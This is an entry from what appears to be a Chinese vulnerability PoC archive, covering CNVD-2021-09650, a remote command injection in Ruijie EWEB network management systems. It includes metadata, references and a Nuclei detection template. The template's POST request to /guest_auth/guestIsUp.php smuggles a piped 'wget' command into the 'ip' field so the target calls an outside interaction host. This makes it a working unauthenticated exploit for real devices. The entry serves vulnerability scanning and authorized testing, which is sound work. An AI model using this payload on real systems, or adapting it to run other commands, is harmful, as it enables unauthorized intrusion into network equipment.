---
title: 'CNVD-2021-09650: Ruijie Networks-EWEB Network Management System - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie Networks-EWEB Network Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-09650.yaml
biupoc_url: https://poc.biu.life/ti/XTAmg4IftxXh5vTgnndlWuLqjEinZ4bMd5b_8lpp-6Xw83d6DnDBpg_PfEqHjmkxBpH-UreYAZszBKngV-eFSUicRs0pBhnbNXNwfmORcd4_lLd4PO-TRxN7nmMKyU4W9GhaRTG5hII
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09650
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-09650.yaml
- https://s4e.io/tools/ruijie-networks-eweb-network-management-system-remote-code-execution-cnvd-2021-09650
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2021-09650.yaml
- https://gitea.interbiznw.com/qwqdanchun/fscan/src/commit/5537eb8b80f7f07175de63b2065cbdd23210ef0b/WebScan/pocs/ruijie-rce-cnvd-2021-09650.yml
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-eweb-rce-cnvd-2021-09650.yml
- https://blog.csdn.net/qq_35938621/article/details/124182275
- https://stack.chaitin.com/poc/detail/1035
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10001
- https://nvd.nist.gov/vuln/detail/CVE-2020-36870
---

# CNVD-2021-09650: Ruijie Networks-EWEB Network Management System - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XTAmg4IftxXh5vTgnndlWuLqjEinZ4bMd5b_8lpp-6Xw83d6DnDBpg_PfEqHjmkxBpH-UreYAZszBKngV-eFSUicRs0pBhnbNXNwfmORcd4_lLd4PO-TRxN7nmMKyU4W9GhaRTG5hII) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie Networks-EWEB Network Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie EWEB Gateway Platform is susceptible to remote command injection attacks.

## PoC

```yaml
id: CNVD-2021-09650

info:
  name: Ruijie Networks-EWEB Network Management System - Remote Code Execution
  author: daffainfo,pikpikcu
  severity: critical
  description: Ruijie EWEB Gateway Platform is susceptible to remote command injection attacks.
  reference:
    - http://j0j0xsec.top/2021/04/22/%E9%94%90%E6%8D%B7EWEB%E7%BD%91%E5%85%B3%E5%B9%B3%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E/
    - https://github.com/yumusb/EgGateWayGetShell_py/blob/main/eg.py
    - https://www.ruijienetworks.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: cnvd,cnvd2021,ruijie,rce,vuln

http:
  - raw:
      - |
        POST /guest_auth/guestIsUp.php HTTP/1.1
        Host: {{Hostname}}

        mac=1&ip=127.0.0.1|wget {{interactsh-url}}

    unsafe: true
    matchers:
      - type: word
        part: interactsh_protocol
        name: http
        words:
          - "http"
# digest: 4a0a00473045022100be0178ddb464bf7327fe5161b31ccf7b689a67c1ca5b9ad9f1134a5e467bd67402206d9eed3e9ec28590a28e50ae2f85b338d08fd2f45fba9bdc1902137ce4ff2dcf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-09650-ruijie-networks-eweb-network-management-system-remote-code-execution.yaml`](../../pocs/2025/2025_cnvd-2021-09650-ruijie-networks-eweb-network-management-system-remote-code-execution.yaml)


## 参考链接

- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09650
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-09650.yaml
- https://s4e.io/tools/ruijie-networks-eweb-network-management-system-remote-code-execution-cnvd-2021-09650
- https://github.com/NightRang3r/misc_nuclei_templates/blob/main/CNVD-2021-09650.yaml
- https://gitea.interbiznw.com/qwqdanchun/fscan/src/commit/5537eb8b80f7f07175de63b2065cbdd23210ef0b/WebScan/pocs/ruijie-rce-cnvd-2021-09650.yml
- https://github.com/chaitin/xray/blob/master/pocs/ruijie-eweb-rce-cnvd-2021-09650.yml
- https://blog.csdn.net/qq_35938621/article/details/124182275
- https://stack.chaitin.com/poc/detail/1035
- https://www.ruijie.com/en-global/support/securityBulletins/cybersecurity_bulletins/10001
- https://nvd.nist.gov/vuln/detail/CVE-2020-36870
